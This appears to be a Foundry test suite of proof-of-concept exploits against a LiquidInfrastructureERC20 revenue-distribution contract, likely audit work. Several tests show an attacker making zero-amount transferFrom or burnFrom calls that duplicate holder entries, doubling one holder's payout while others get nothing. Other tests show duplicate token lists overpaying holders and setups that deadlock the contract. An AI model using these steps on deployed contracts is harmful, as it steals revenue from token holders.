// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.12;

import "forge-std/Test.sol";
import "contracts/LiquidInfrastructureERC20.sol";

contract RevenueToken {
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        if (balanceOf[msg.sender] < amount) {
            return false;
        }
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract U02F1Test is Test {
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal carol = makeAddr("carol");
    address internal dummy = makeAddr("dummy");
    address internal attacker = makeAddr("attacker");

    RevenueToken internal revenue;
    RevenueToken internal otherRevenue;

    function setUp() public {
        revenue = new RevenueToken();
        otherRevenue = new RevenueToken();
    }

    function _deploy(
        uint256 minPeriod,
        address[] memory approved,
        address[] memory distributable
    ) internal returns (LiquidInfrastructureERC20) {
        address[] memory managed = new address[](0);
        return
            new LiquidInfrastructureERC20(
                "Liquid Infrastructure",
                "LIQ",
                managed,
                approved,
                minPeriod,
                distributable
            );
    }

    function _approvedPair() internal view returns (address[] memory approved) {
        approved = new address[](2);
        approved[0] = alice;
        approved[1] = bob;
    }

    function _approvedTriple() internal view returns (address[] memory approved) {
        approved = new address[](3);
        approved[0] = alice;
        approved[1] = bob;
        approved[2] = carol;
    }

    function _fund(RevenueToken token, address to, uint256 amount) internal {
        token.mint(address(this), amount);
        token.transfer(to, amount);
    }

    function _makeDue(LiquidInfrastructureERC20 erc, uint256 period) internal {
        vm.roll(erc.LastDistribution() + period);
    }

    function test_ZeroAmountTransfersDuplicateHolderAndStealRevenue() public {
        address[] memory distributable = new address[](1);
        distributable[0] = address(revenue);
        LiquidInfrastructureERC20 erc = _deploy(5, _approvedTriple(), distributable);

        erc.mint(bob, 100);
        vm.prank(attacker);
        erc.transferFrom(dummy, alice, 0);
        vm.prank(attacker);
        erc.transferFrom(dummy, alice, 0);
        erc.mint(alice, 100);
        erc.mint(carol, 100);
        _fund(revenue, address(erc), 300);
        _makeDue(erc, 5);

        erc.distribute(5);

        assertEq(revenue.balanceOf(bob), 100, "first holder keeps one share");
        assertEq(revenue.balanceOf(alice), 200, "duplicate entries multiply payout");
        assertEq(revenue.balanceOf(carol), 0, "later holder loses revenue");
    }

    function test_ZeroBurnAppendsZeroAndExtendsDistribution() public {
        address[] memory approved = new address[](1);
        approved[0] = alice;
        address[] memory distributable = new address[](1);
        distributable[0] = address(revenue);
        LiquidInfrastructureERC20 erc = _deploy(100, approved, distributable);

        erc.mint(alice, 100);
        vm.prank(attacker);
        erc.burnFrom(dummy, 0);
        _fund(revenue, address(erc), 100);
        _makeDue(erc, 100);

        erc.distribute(1);
        assertTrue(erc.LockedForDistribution(), "zero entry remains after holder payout");

        erc.distribute(1);
        assertFalse(erc.LockedForDistribution(), "zero entry is eventually processed");
    }

    function test_ZeroMinDistributionPeriodDeadlocksMintAndBurn() public {
        address[] memory approved = new address[](1);
        approved[0] = alice;
        address[] memory distributable = new address[](0);
        LiquidInfrastructureERC20 erc = _deploy(0, approved, distributable);

        erc.mint(alice, 100);

        vm.prank(alice);
        vm.expectRevert(bytes("must distribute before minting or burning"));
        erc.burn(1);

        vm.prank(alice);
        vm.expectRevert(bytes("must distribute before minting or burning"));
        erc.burnAndDistribute(1);

        vm.expectRevert(bytes("must distribute before minting or burning"));
        erc.mint(alice, 1);
    }

    function test_DuplicateDistributableTokenOvercommitsBalance() public {
        address[] memory distributable = new address[](2);
        distributable[0] = address(revenue);
        distributable[1] = address(revenue);
        LiquidInfrastructureERC20 erc = _deploy(5, _approvedPair(), distributable);

        erc.mint(alice, 100);
        erc.mint(bob, 100);
        _fund(revenue, address(erc), 200);
        _makeDue(erc, 5);

        erc.distribute(2);

        assertEq(revenue.balanceOf(alice), 200, "first entry is paid twice");
        assertEq(revenue.balanceOf(bob), 0, "duplicate entitlement consumes later payout");
    }

    function test_LongerTokenListMidEpochRevertsDistribution() public {
        address[] memory distributable = new address[](1);
        distributable[0] = address(revenue);
        LiquidInfrastructureERC20 erc = _deploy(5, _approvedPair(), distributable);

        erc.mint(alice, 100);
        erc.mint(bob, 100);
        _fund(revenue, address(erc), 200);
        _makeDue(erc, 5);
        erc.distribute(1);
        assertTrue(erc.LockedForDistribution(), "epoch is mid-flight");

        address[] memory longer = new address[](2);
        longer[0] = address(revenue);
        longer[1] = address(otherRevenue);
        erc.setDistributableERC20s(longer);

        vm.expectRevert();
        erc.distribute(1);
    }

    function test_SelfTokenListRevertsDistribution() public {
        address[] memory approved = new address[](1);
        approved[0] = alice;
        address[] memory distributable = new address[](0);
        LiquidInfrastructureERC20 erc = _deploy(5, approved, distributable);

        erc.mint(alice, 100);
        distributable = new address[](1);
        distributable[0] = address(erc);
        erc.setDistributableERC20s(distributable);
        _makeDue(erc, 5);

        vm.expectRevert(bytes("distribution in progress"));
        erc.distribute(1);
    }

    function test_CleanupLeavesDuplicateThatOverpaysAfterReentry() public {
        address[] memory distributable = new address[](1);
        distributable[0] = address(revenue);
        LiquidInfrastructureERC20 erc = _deploy(5, _approvedTriple(), distributable);

        vm.prank(attacker);
        erc.transferFrom(dummy, alice, 0);
        vm.prank(attacker);
        erc.transferFrom(dummy, alice, 0);
        erc.mint(alice, 100);

        vm.prank(alice);
        erc.transfer(bob, 100);
        vm.prank(bob);
        erc.transfer(alice, 100);
        erc.mint(carol, 100);
        _fund(revenue, address(erc), 200);
        _makeDue(erc, 5);

        erc.distribute(3);

        assertEq(revenue.balanceOf(alice), 200, "stale duplicate survives cleanup and reentry");
        assertEq(revenue.balanceOf(carol), 0, "stale duplicate consumes later revenue");
    }
}
